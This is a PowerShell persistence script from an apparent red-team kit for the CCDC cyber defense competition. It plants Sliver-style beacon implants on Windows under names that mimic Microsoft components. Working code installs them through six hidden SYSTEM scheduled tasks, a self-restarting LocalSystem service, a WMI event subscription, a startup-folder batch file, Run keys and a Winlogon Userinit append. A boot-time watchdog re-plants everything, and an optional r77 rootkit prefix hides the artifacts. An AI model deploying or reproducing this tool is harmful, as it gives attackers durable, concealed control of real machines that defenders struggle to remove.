# CCDC Windows Phase 3 - Persistence: Task Watchdog Planter (MEGA)
# Plants implants in 5 locations with 12 independent auto-run mechanisms.
# MITRE ATT&CK: T1053.005 T1547.001 T1543.003 1546.003 T1547.009
#
# Mechanisms:
#   Tasks     (6): PerfTrack, Defrag, NetTrace, USOPrivate, DiskCleanup, Registry
#   Service   (1): WMIPerfBroker (Automatic, LocalSystem) -- survives task deletion
#   WMI Sub   (1): 20-min interval ActiveScriptEventConsumer -- hidden in WMI repo
#   Startup   (1): All-users startup folder .bat -- fires on every user logon
#   Run Keys  (2): HKCU Run + HKLM Wow6432Node Run -- separate registry paths
#   Userinit  (1): Winlogon\Userinit append -- fires before desktop loads
#   Watchdog  (1): HKLM Run -> PS1 that re-plants ALL mechanisms above on boot
#
# Drop locations:
#   C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache\
#   C:\Windows\System32\spool\drivers\color\
#   C:\Windows\System32\                            (blends with system binaries)
#   C:\Windows\ServiceProfiles\NetworkService\AppData\Local\Temp\
#   C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\  (also auto-runs)
#
# Run as: Administrator
#Requires -RunAsAdministrator
#Requires -Version 5.1

$ErrorActionPreference = "Continue"

function Write-Info    { param($m) Write-Host "[*] $m" -ForegroundColor Cyan    }
function Write-Success { param($m) Write-Host "[+] $m" -ForegroundColor Green   }
function Write-Warn    { param($m) Write-Host "[!] $m" -ForegroundColor Yellow  }
function Write-Err     { param($m) Write-Host "[-] $m" -ForegroundColor Red     }
function Write-Section { param($m) Write-Host "`n====[ $m ]====" -ForegroundColor Magenta }

Write-Host ""
Write-Warn "================================================================"
Write-Warn " CCDC Phase 3 -- Task Watchdog Planter (6 tasks + watchdog)"
Write-Warn "================================================================"
Write-Host ""

# --- Prompt for implant paths ---
Write-Info "Beacons are typically downloaded to the current directory by AUTODEPLOY."
Write-Info "e.g.  C:\Users\Administrator\beac07   and   C:\Users\Administrator\ses08"
Write-Host ""
$BeaconPath  = Read-Host "Enter full path to beacon implant (e.g. C:\Users\Administrator\beac07)"
$SessionPath = Read-Host "Enter full path to session implant (e.g. C:\Users\Administrator\ses08)"

# --- r77 prefix prompt ---
$r77Answer = Read-Host "Prepend `$77 prefix to dropped files/reg values for r77 hiding? (y/N)"
$pfx = ''
if ($r77Answer -match '^[Yy]') { $pfx = '$77' }
if ($pfx) {
    Write-Warn "r77 mode ENABLED -- artifacts prefixed: $pfx"
} else {
    Write-Info "r77 mode: disabled"
}

# --- Input validation ---
Write-Section "Input Validation"
foreach ($p in @($BeaconPath, $SessionPath)) {
    if (-not (Test-Path $p -PathType Leaf)) {
        Write-Err "File not found: $p"
        exit 1
    }
}
$BeaconPath  = (Resolve-Path $BeaconPath).Path
$SessionPath = (Resolve-Path $SessionPath).Path
Write-Info "Beacon  : $BeaconPath"
Write-Info "Session : $SessionPath"

# --- Shell repair: reset Winlogon\Shell to explorer.exe if it was corrupted ---
Write-Section "Shell Repair"
try {
    $wlKey    = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    $curShell = (Get-ItemProperty $wlKey -Name "Shell" -ErrorAction Stop).Shell
    if ($curShell -ne "explorer.exe") {
        Set-ItemProperty $wlKey -Name "Shell" -Value "explorer.exe" -Force
        Write-Warn "Shell was [$curShell] -- reset to explorer.exe"
    } else {
        Write-Info "Shell already clean: explorer.exe"
    }
} catch { Write-Warn "Shell repair check failed: $_" }

# --- Userinit: ensure base value is sane (do not strip -- we append beacon later) ---
try {
    $wlKey  = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    $curUI  = (Get-ItemProperty $wlKey -Name "Userinit" -ErrorAction Stop).Userinit
    $clean  = "$env:SystemRoot\system32\userinit.exe,"
    if (-not $curUI.TrimStart().StartsWith($clean.TrimEnd(','))) {
        Set-ItemProperty $wlKey -Name "Userinit" -Value $clean -Force
        Write-Warn "Userinit base was corrupt [$curUI] -- reset to base, will append beacon below"
    } else {
        Write-Info "Userinit base OK"
    }
} catch { Write-Warn "Userinit check failed: $_" }

# --- Drop directories ---
$DropDirs = @(
    "C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache",
    "$env:SystemRoot\System32\spool\drivers\color"
)
# Additional drop locations
$DropSys32   = "$env:SystemRoot\System32"
$DropSvcProf = "$env:SystemRoot\ServiceProfiles\NetworkService\AppData\Local\Temp"
$DropStartup = "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"

foreach ($d in (@($DropDirs) + @($DropSvcProf, $DropStartup))) {
    if (-not (Test-Path $d)) {
        try { New-Item -ItemType Directory -Path $d -Force | Out-Null } catch {}
    }
    try {
        $obj = Get-Item $d -Force -ErrorAction Stop
        $obj.Attributes = $obj.Attributes -bor [System.IO.FileAttributes]::Hidden
    } catch {}
}

$psExe = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"

$script:DropIdx = 0
function Get-DropDir {
    $d = $DropDirs[$script:DropIdx % $DropDirs.Count]
    $script:DropIdx++
    return $d
}

function Copy-Hidden {
    param([string]$Source, [string]$Dest)
    try {
        $dir = Split-Path $Dest -Parent
        if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        Copy-Item -Path $Source -Destination $Dest -Force -ErrorAction Stop
        $item = Get-Item $Dest -Force
        $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
        return $Dest
    } catch {
        Write-Warn "Copy failed to $Dest : $_"
        return $null
    }
}

$script:Ok   = 0
$script:Fail = 0

# =============================================================================
# SCHEDULED TASKS (6 mechanisms)
# =============================================================================
Write-Section "Scheduled Tasks (1-6)"

$script:TaskSvc = $null
try { $script:TaskSvc = New-Object -ComObject Schedule.Service; $script:TaskSvc.Connect() } catch { Write-Warn "Task Scheduler COM unavailable" }

function New-PersistTask {
    param(
        [string]$TaskName,
        [string]$TaskFolder,
        [string]$PayloadPath,
        [string]$Description
    )
    try {
        if ($script:TaskSvc) {
            $parts = $TaskFolder.Trim('\').Split('\')
            $cur   = $script:TaskSvc.GetFolder("\")
            foreach ($part in $parts) {
                try { $cur = $cur.GetFolder($part) } catch { $cur = $cur.CreateFolder($part) }
            }
        }

        $action      = New-ScheduledTaskAction -Execute "`"$PayloadPath`""
        # Both triggers on every task: fires at boot AND every 5 min while running.
        # Boot-only tasks die permanently if killed; interval-only tasks miss the first
        # boot window. Combining both covers all cases.
        $bootTrigger = New-ScheduledTaskTrigger -AtStartup
        $intTrigger  = New-ScheduledTaskTrigger `
            -RepetitionInterval (New-TimeSpan -Minutes 5) `
            -RepetitionDuration (New-TimeSpan -Days 3650) `
            -Once -At (Get-Date).AddSeconds(60)
        $settings  = New-ScheduledTaskSettingsSet -Hidden -StartWhenAvailable -RunOnlyIfNetworkAvailable:$false
        $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
        $taskPath  = "\$TaskFolder\"

        Unregister-ScheduledTask -TaskName $TaskName -TaskPath $taskPath -Confirm:$false -ErrorAction SilentlyContinue
        Register-ScheduledTask `
            -TaskName    $TaskName `
            -TaskPath    $taskPath `
            -Action      $action `
            -Trigger     @($bootTrigger, $intTrigger) `
            -Settings    $settings `
            -Principal   $principal `
            -Description $Description `
            -Force -ErrorAction Stop | Out-Null
        Write-Success "  Task $taskPath$TaskName -> $PayloadPath"
        return $true
    } catch {
        Write-Err "  Task $TaskName failed: $_"
        return $false
    }
}

# Copy payloads into hidden drop dirs (original 2 locations)
$tb1 = Copy-Hidden $BeaconPath  (Join-Path (Get-DropDir) "${pfx}perftrack-collector.exe")
$tb2 = Copy-Hidden $BeaconPath  (Join-Path (Get-DropDir) "${pfx}stor-optimizer.exe")
$tb3 = Copy-Hidden $BeaconPath  (Join-Path (Get-DropDir) "${pfx}netdiag-logger.exe")
$ts1 = Copy-Hidden $SessionPath (Join-Path (Get-DropDir) "${pfx}wusvc-handler.exe")
$ts2 = Copy-Hidden $SessionPath (Join-Path (Get-DropDir) "${pfx}silentcleanup-svc.exe")
$ts3 = Copy-Hidden $SessionPath (Join-Path (Get-DropDir) "${pfx}regbackup-svc.exe")

# Additional copies -- System32 (service + Userinit target) and NetworkService profile
$tbSys  = Copy-Hidden $BeaconPath  (Join-Path $DropSys32   "${pfx}diagtrack-collector.exe")
$tsSys  = Copy-Hidden $SessionPath (Join-Path $DropSys32   "${pfx}usosvc-handler.exe")
$tbSvc  = Copy-Hidden $BeaconPath  (Join-Path $DropSvcProf "${pfx}diagtrack-collector.exe")
$tsSvc  = Copy-Hidden $SessionPath (Join-Path $DropSvcProf "${pfx}usosvc-handler.exe")
Write-Info "Extra copies: System32=$($null -ne $tbSys)  SvcProf=$($null -ne $tbSvc)"

# [1] beacon - AtStartup
Write-Info "[1/6] PerfTrack-StandardCollector -- beacon (AtStartup)"
if ($tb1 -and (New-PersistTask "PerfTrack-StandardCollector" "Microsoft\Windows\PerfTrack"  $tb1 "Microsoft Diagnostics Hub standard data collector service")) { $script:Ok++ } else { $script:Fail++ }

# [2] beacon - Boot + 5min
Write-Info "[2/6] StorOptimizer -- beacon (Boot + 5min)"
if ($tb2 -and (New-PersistTask "StorOptimizer"               "Microsoft\Windows\Defrag"      $tb2 "Windows storage optimization service host"))                        { $script:Ok++ } else { $script:Fail++ }

# [3] beacon - Boot + 5min
Write-Info "[3/6] NetworkDiagLogger -- beacon (Boot + 5min)"
if ($tb3 -and (New-PersistTask "NetworkDiagLogger"           "Microsoft\Windows\NetTrace"    $tb3 "Windows network diagnostic event logger"))                          { $script:Ok++ } else { $script:Fail++ }

# [4] session - Boot + 5min
Write-Info "[4/6] UsoCore-ServiceHandler -- session (Boot + 5min)"
if ($ts1 -and (New-PersistTask "UsoCore-ServiceHandler"      "Microsoft\Windows\USOPrivate"  $ts1 "Windows Update notification icon handler"))                         { $script:Ok++ } else { $script:Fail++ }

# [5] session - Boot + 5min
Write-Info "[5/6] SilentCleanup2 -- session (Boot + 5min)"
if ($ts2 -and (New-PersistTask "SilentCleanup2"              "Microsoft\Windows\DiskCleanup" $ts2 "Windows disk storage cleanup optimization service"))                { $script:Ok++ } else { $script:Fail++ }

# [6] session - Boot + 5min
Write-Info "[6/6] RegIdleBackup2 -- session (Boot + 5min)"
if ($ts3 -and (New-PersistTask "RegIdleBackup2"              "Microsoft\Windows\Registry"    $ts3 "Windows registry idle backup service host"))                        { $script:Ok++ } else { $script:Fail++ }

# =============================================================================
# SECTION B -- WINDOWS SERVICE  (T1543.003)
# Registers beacon as an Automatic LocalSystem service -- survives task deletion.
# Sliver EXE won't satisfy SCM protocol; set failure action to restart so SCM
# relaunches it every time it "fails" (i.e. every time it is killed).
# =============================================================================
Write-Section "Windows Service (7)"
$svcName    = "${pfx}WMIPerfBroker"
$svcDisplay = "WMI Performance Broker"
$svcBin     = if ($tbSys) { $tbSys } else { $tb1 }
try {
    $existing = Get-Service -Name $svcName -ErrorAction SilentlyContinue
    if ($existing) {
        Stop-Service -Name $svcName -Force -ErrorAction SilentlyContinue
        & sc.exe delete $svcName 2>&1 | Out-Null
        Start-Sleep -Seconds 1
    }
    & sc.exe create $svcName binPath= "`"$svcBin`"" type= own start= auto DisplayName= "$svcDisplay" 2>&1 | Out-Null
    & sc.exe description $svcName "Provides WMI performance data aggregation for Windows diagnostics." 2>&1 | Out-Null
    & sc.exe failure $svcName reset= 86400 actions= restart/5000/restart/5000/restart/5000 2>&1 | Out-Null
    & sc.exe start $svcName 2>&1 | Out-Null
    Write-Success "  Service $svcName created (Automatic/LocalSystem) -> $svcBin"
    $script:Ok++
} catch {
    Write-Warn "  Service creation failed: $_"
    $script:Fail++
}

# =============================================================================
# SECTION C -- WMI PERMANENT SUBSCRIPTION  (T1546.003)
# Hidden in WMI repository -- survives task deletion and service removal.
# =============================================================================
Write-Section "WMI Subscription (8)"
$wmiBeacon   = if ($tb1) { $tb1 } else { $tbSys }
$wmiTimerId  = "${pfx}PerfWatchdog_HB"
$wmiFilter   = "${pfx}PerfWatchdogFilter"
$wmiConsumer = "${pfx}PerfWatchdogConsumer"
$wmiVbs      = @"
Dim oShell, oFso
Set oFso   = CreateObject("Scripting.FileSystemObject")
Set oShell = CreateObject("WScript.Shell")
If oFso.FileExists("$wmiBeacon") Then
    oShell.Run Chr(34) & "$wmiBeacon" & Chr(34), 0, False
End If
"@
try {
    # Interval timer -- fires every 20 minutes
    $timer = Set-WmiInstance -Namespace 'root\cimv2' -Class '__IntervalTimerInstruction' `
        -Arguments @{ TimerId = $wmiTimerId; IntervalBetweenEvents = [UInt32]1200000 } -ErrorAction Stop

    # Event filter
    $filter = Set-WmiInstance -Namespace 'root\subscription' -Class '__EventFilter' `
        -Arguments @{
            Name           = $wmiFilter
            EventNamespace = 'root\cimv2'
            QueryLanguage  = 'WQL'
            Query          = "SELECT * FROM __TimerEvent WHERE TimerID = '$wmiTimerId'"
        } -ErrorAction Stop

    # VBScript consumer
    $consumer = Set-WmiInstance -Namespace 'root\subscription' -Class 'ActiveScriptEventConsumer' `
        -Arguments @{
            Name             = $wmiConsumer
            ScriptingEngine  = 'VBScript'
            ScriptText       = $wmiVbs
        } -ErrorAction Stop

    # Binding
    Set-WmiInstance -Namespace 'root\subscription' -Class '__FilterToConsumerBinding' `
        -Arguments @{ Filter = $filter; Consumer = $consumer } -ErrorAction Stop | Out-Null

    Write-Success "  WMI subscription planted: $wmiFilter / $wmiConsumer (20-min interval)"
    $script:Ok++
} catch {
    Write-Warn "  WMI subscription failed: $_"
    $script:Fail++
}

# =============================================================================
# SECTION D -- ALL-USERS STARTUP FOLDER  (T1547.001 variant)
# Fires for every user logon including Administrator.
# =============================================================================
Write-Section "Startup Folder (9)"
$startupBat  = Join-Path $DropStartup "${pfx}wintelemetry.bat"
$startupBeacon = if ($tbSys) { $tbSys } else { $tb1 }
$batContent  = "@echo off`r`nstart /b `"`" `"$startupBeacon`"`r`n"
try {
    [System.IO.File]::WriteAllText($startupBat, $batContent, [System.Text.Encoding]::ASCII)
    $item = Get-Item $startupBat -Force
    $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
    Write-Success "  Startup folder: $startupBat"
    $script:Ok++
} catch {
    Write-Warn "  Startup folder write failed: $_"
    $script:Fail++
}

# =============================================================================
# SECTION E -- ADDITIONAL REGISTRY RUN KEYS  (T1547.001)
# HKCU fires on Administrator logon; Wow6432Node is a separate registry path.
# =============================================================================
Write-Section "Extra Run Keys (10-11)"
$runBeacon = if ($tbSys) { $tbSys } else { $tb1 }
$runCmd64  = "`"$runBeacon`""
try {
    Set-ItemProperty "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" `
        -Name "${pfx}WinTelemetryAgent" -Value $runCmd64 -Type String -Force
    Write-Success "  HKCU Run\${pfx}WinTelemetryAgent -> $runBeacon"
    $script:Ok++
} catch { Write-Warn "  HKCU Run key failed: $_"; $script:Fail++ }

try {
    Set-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run" `
        -Name "${pfx}WinTelemetryCore" -Value $runCmd64 -Type String -Force
    Write-Success "  HKLM Wow6432Node Run\${pfx}WinTelemetryCore -> $runBeacon"
    $script:Ok++
} catch { Write-Warn "  Wow6432Node Run key failed: $_"; $script:Fail++ }

# =============================================================================
# SECTION F -- WINLOGON USERINIT APPEND  (T1547.001)
# Appends beacon to Userinit -- fires as SYSTEM before desktop loads.
# =============================================================================
Write-Section "Winlogon Userinit (12)"
$userinit    = "$env:SystemRoot\system32\userinit.exe,"
$uiBeacon    = if ($tbSys) { $tbSys } else { $tb1 }
$uiAppend    = " $uiBeacon,"
try {
    $wlKey   = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    $curUI   = (Get-ItemProperty $wlKey -Name "Userinit" -ErrorAction Stop).Userinit
    if ($curUI -notlike "*$uiBeacon*") {
        $newUI = $curUI.TrimEnd(',').TrimEnd() + ",$uiBeacon,"
        Set-ItemProperty $wlKey -Name "Userinit" -Value $newUI -Force
        Write-Success "  Userinit -> $newUI"
    } else {
        Write-Info "  Userinit already contains beacon path"
    }
    $script:Ok++
} catch {
    Write-Warn "  Userinit append failed: $_"
    $script:Fail++
}

# =============================================================================
# WATCHDOG + HKLM RUN LAUNCHER
# =============================================================================
Write-Section "Watchdog + Boot Launcher"

$watchdogPath = Join-Path $DropDirs[0] "${pfx}task-watchdog.ps1"

# Build per-task lines to embed in the watchdog (paths baked in at plant time)
$taskLines = @(
    "    @{ Name='PerfTrack-StandardCollector'; Folder='Microsoft\Windows\PerfTrack';  Payload='$tb1' }",
    "    @{ Name='StorOptimizer';               Folder='Microsoft\Windows\Defrag';      Payload='$tb2' }",
    "    @{ Name='NetworkDiagLogger';           Folder='Microsoft\Windows\NetTrace';    Payload='$tb3' }",
    "    @{ Name='UsoCore-ServiceHandler';      Folder='Microsoft\Windows\USOPrivate';  Payload='$ts1' }",
    "    @{ Name='SilentCleanup2';             Folder='Microsoft\Windows\DiskCleanup'; Payload='$ts2' }",
    "    @{ Name='RegIdleBackup2';             Folder='Microsoft\Windows\Registry';    Payload='$ts3' }"
)
$taskBlock = $taskLines -join "`r`n"

$wdSvcName    = $svcName
$wdSvcBin     = $svcBin
$wdRunBeacon  = $runBeacon
$wdStartupBat = $startupBat
$wdStartupBin = $startupBeacon
$wdWmiTimer   = $wmiTimerId
$wdWmiFilter  = $wmiFilter
$wdWmiConsumer= $wmiConsumer
$wdWmiBeacon  = $wmiBeacon
$wdWmiVbs     = $wmiVbs
$wdUiBeacon   = $uiBeacon
$wdPfx        = $pfx
$wdPsExe      = $psExe

$watchdogScript = '$ErrorActionPreference = ''SilentlyContinue''' + "`r`n"
$watchdogScript += '$tasks = @(' + "`r`n"
$watchdogScript += $taskBlock + "`r`n"
$watchdogScript += ')' + "`r`n"

# Bake all runtime values into the watchdog at plant time
$watchdogScript += "`$wdSvcName    = '$wdSvcName'`r`n"
$watchdogScript += "`$wdSvcBin     = '$wdSvcBin'`r`n"
$watchdogScript += "`$wdRunBeacon  = '$wdRunBeacon'`r`n"
$watchdogScript += "`$wdPfx        = '$wdPfx'`r`n"
$watchdogScript += "`$wdStartupBat = '$wdStartupBat'`r`n"
$watchdogScript += "`$wdStartupBin = '$wdStartupBin'`r`n"
$watchdogScript += "`$wdWmiTimer   = '$wdWmiTimer'`r`n"
$watchdogScript += "`$wdWmiFilter  = '$wdWmiFilter'`r`n"
$watchdogScript += "`$wdWmiConsumer= '$wdWmiConsumer'`r`n"
$watchdogScript += "`$wdWmiBeacon  = '$wdWmiBeacon'`r`n"
$watchdogScript += "`$wdUiBeacon   = '$wdUiBeacon'`r`n"
# WMI VBScript baked in via here-string
$escapedVbs = $wmiVbs.Replace("'", "''")
$watchdogScript += "`$wdWmiVbs = '$escapedVbs'`r`n"

$watchdogScript += @'

# ---- SCHEDULED TASKS ----
$scom = New-Object -ComObject Schedule.Service
$scom.Connect()
foreach ($t in $tasks) {
    if (-not (Get-ScheduledTask -TaskName $t.Name -ErrorAction SilentlyContinue)) {
        $action      = New-ScheduledTaskAction -Execute "`"$($t.Payload)`""
        $bootTrigger = New-ScheduledTaskTrigger -AtStartup
        $intTrigger  = New-ScheduledTaskTrigger -RepetitionInterval (New-TimeSpan -Minutes 5) `
            -RepetitionDuration (New-TimeSpan -Days 3650) -Once -At (Get-Date).AddSeconds(60)
        $settings  = New-ScheduledTaskSettingsSet -Hidden -StartWhenAvailable -RunOnlyIfNetworkAvailable:$false
        $principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
        $taskPath  = "\$($t.Folder)\"
        try {
            $parts = $t.Folder.Trim('\').Split('\')
            $cur   = $scom.GetFolder("\")
            foreach ($part in $parts) { try { $cur = $cur.GetFolder($part) } catch { $cur = $cur.CreateFolder($part) } }
        } catch {}
        Register-ScheduledTask -TaskName $t.Name -TaskPath $taskPath -Action $action `
            -Trigger @($bootTrigger, $intTrigger) -Settings $settings -Principal $principal `
            -Force -ErrorAction SilentlyContinue | Out-Null
    }
}

# ---- WINDOWS SERVICE ----
$svcObj = Get-Service -Name $wdSvcName -ErrorAction SilentlyContinue
if (-not $svcObj) {
    & sc.exe create $wdSvcName binPath= "`"$wdSvcBin`"" type= own start= auto DisplayName= "WMI Performance Broker" 2>&1 | Out-Null
    & sc.exe failure $wdSvcName reset= 86400 actions= restart/5000/restart/5000/restart/5000 2>&1 | Out-Null
    & sc.exe start   $wdSvcName 2>&1 | Out-Null
} elseif ($svcObj.StartType -ne 'Automatic') {
    & sc.exe config $wdSvcName start= auto 2>&1 | Out-Null
    & sc.exe start  $wdSvcName 2>&1 | Out-Null
}

# ---- WMI SUBSCRIPTION ----
$wmiCheck = Get-WmiObject -Namespace 'root\subscription' -Class 'ActiveScriptEventConsumer' `
    -Filter "Name='$wdWmiConsumer'" -ErrorAction SilentlyContinue
if (-not $wmiCheck) {
    try {
        $timer    = Set-WmiInstance -Namespace 'root\cimv2' -Class '__IntervalTimerInstruction' `
            -Arguments @{ TimerId = $wdWmiTimer; IntervalBetweenEvents = [UInt32]1200000 }
        $filter   = Set-WmiInstance -Namespace 'root\subscription' -Class '__EventFilter' `
            -Arguments @{ Name=$wdWmiFilter; EventNamespace='root\cimv2'; QueryLanguage='WQL';
                          Query="SELECT * FROM __TimerEvent WHERE TimerID = '$wdWmiTimer'" }
        $consumer = Set-WmiInstance -Namespace 'root\subscription' -Class 'ActiveScriptEventConsumer' `
            -Arguments @{ Name=$wdWmiConsumer; ScriptingEngine='VBScript'; ScriptText=$wdWmiVbs }
        Set-WmiInstance -Namespace 'root\subscription' -Class '__FilterToConsumerBinding' `
            -Arguments @{ Filter=$filter; Consumer=$consumer } | Out-Null
    } catch {}
}

# ---- STARTUP FOLDER .BAT ----
if (-not (Test-Path $wdStartupBat)) {
    try {
        $bat = "@echo off`r`nstart /b `"`" `"$wdStartupBin`"`r`n"
        [System.IO.File]::WriteAllText($wdStartupBat, $bat, [System.Text.Encoding]::ASCII)
        (Get-Item $wdStartupBat -Force).Attributes = 'Hidden'
    } catch {}
}

# ---- HKCU RUN KEY ----
$hkcuRun = "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
if (-not (Get-ItemProperty $hkcuRun -Name "${wdPfx}WinTelemetryAgent" -ErrorAction SilentlyContinue)) {
    Set-ItemProperty $hkcuRun -Name "${wdPfx}WinTelemetryAgent" -Value "`"$wdRunBeacon`"" -Type String -Force -ErrorAction SilentlyContinue
}

# ---- WOW6432NODE RUN KEY ----
$wow64Run = "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run"
if (-not (Get-ItemProperty $wow64Run -Name "${wdPfx}WinTelemetryCore" -ErrorAction SilentlyContinue)) {
    Set-ItemProperty $wow64Run -Name "${wdPfx}WinTelemetryCore" -Value "`"$wdRunBeacon`"" -Type String -Force -ErrorAction SilentlyContinue
}

# ---- WINLOGON USERINIT ----
try {
    $wlKey = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    $curUI = (Get-ItemProperty $wlKey -Name "Userinit" -ErrorAction Stop).Userinit
    if ($curUI -notlike "*$wdUiBeacon*") {
        $newUI = $curUI.TrimEnd(',').TrimEnd() + ",$wdUiBeacon,"
        Set-ItemProperty $wlKey -Name "Userinit" -Value $newUI -Force
    }
} catch {}
'@

try {
    [System.IO.File]::WriteAllText($watchdogPath, $watchdogScript, [System.Text.Encoding]::ASCII)
    $item = Get-Item $watchdogPath -Force
    $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
    Write-Success "  Watchdog script written: $watchdogPath"
    $script:Ok++
} catch {
    Write-Err "  Watchdog script write failed: $_"
    $script:Fail++
}

# Single HKLM Run key that fires the watchdog on every boot
$runCmd = "`"$psExe`" -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$watchdogPath`""
try {
    Set-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" `
        -Name "${pfx}WinTaskWatchdog" -Value $runCmd -Type String -Force
    Write-Success "  HKLM Run\${pfx}WinTaskWatchdog -> $watchdogPath"
    $script:Ok++
} catch {
    Write-Err "  HKLM Run watchdog key failed: $_"
    $script:Fail++
}

# =============================================================================
# SUMMARY
# =============================================================================
Write-Host ""
Write-Warn "================================================================"
Write-Warn " MegaStickyBomb -- Complete (12 mechanisms)"
Write-Warn "================================================================"
Write-Host ""
Write-Host "  --- SCHEDULED TASKS (6) ---" -ForegroundColor Magenta
Write-Host "  [1]  \Microsoft\Windows\PerfTrack\PerfTrack-StandardCollector  beacon  Boot+5min" -ForegroundColor Cyan
Write-Host "  [2]  \Microsoft\Windows\Defrag\StorOptimizer                   beacon  Boot+5min" -ForegroundColor Cyan
Write-Host "  [3]  \Microsoft\Windows\NetTrace\NetworkDiagLogger             beacon  Boot+5min" -ForegroundColor Cyan
Write-Host "  [4]  \Microsoft\Windows\USOPrivate\UsoCore-ServiceHandler      session Boot+5min" -ForegroundColor Cyan
Write-Host "  [5]  \Microsoft\Windows\DiskCleanup\SilentCleanup2            session Boot+5min" -ForegroundColor Cyan
Write-Host "  [6]  \Microsoft\Windows\Registry\RegIdleBackup2               session Boot+5min" -ForegroundColor Cyan
Write-Host "  --- SERVICE (1) ---" -ForegroundColor Magenta
Write-Host "  [7]  Service ${pfx}WMIPerfBroker (Automatic/LocalSystem) -> $svcBin" -ForegroundColor Cyan
Write-Host "  --- WMI SUBSCRIPTION (1) ---" -ForegroundColor Magenta
Write-Host "  [8]  WMI root\subscription $wmiConsumer (20-min interval)" -ForegroundColor Cyan
Write-Host "  --- STARTUP FOLDER (1) ---" -ForegroundColor Magenta
Write-Host "  [9]  $startupBat (all-users, every logon)" -ForegroundColor Cyan
Write-Host "  --- EXTRA RUN KEYS (2) ---" -ForegroundColor Magenta
Write-Host "  [10] HKCU Run\${pfx}WinTelemetryAgent" -ForegroundColor Cyan
Write-Host "  [11] HKLM Wow6432Node Run\${pfx}WinTelemetryCore" -ForegroundColor Cyan
Write-Host "  --- USERINIT (1) ---" -ForegroundColor Magenta
Write-Host "  [12] Winlogon\Userinit appended -> $uiBeacon" -ForegroundColor Cyan
Write-Host "  --- WATCHDOG (1) ---" -ForegroundColor Magenta
Write-Host "  [+]  HKLM Run ${pfx}WinTaskWatchdog -> re-plants ALL 12 mechanisms on boot" -ForegroundColor Cyan
Write-Host ""
Write-Host "  Drop locations:" -ForegroundColor Yellow
foreach ($d in (@($DropDirs) + @($DropSys32, $DropSvcProf, $DropStartup))) {
    Write-Host "    $d" -ForegroundColor Yellow
}
Write-Host ""
Write-Success "Result: $($script:Ok) OK  /  $($script:Fail) FAIL  /  13 total"
if ($pfx) { Write-Warn "r77 prefix ENABLED: $pfx" } else { Write-Info "r77 prefix: disabled" }
Write-Host ""
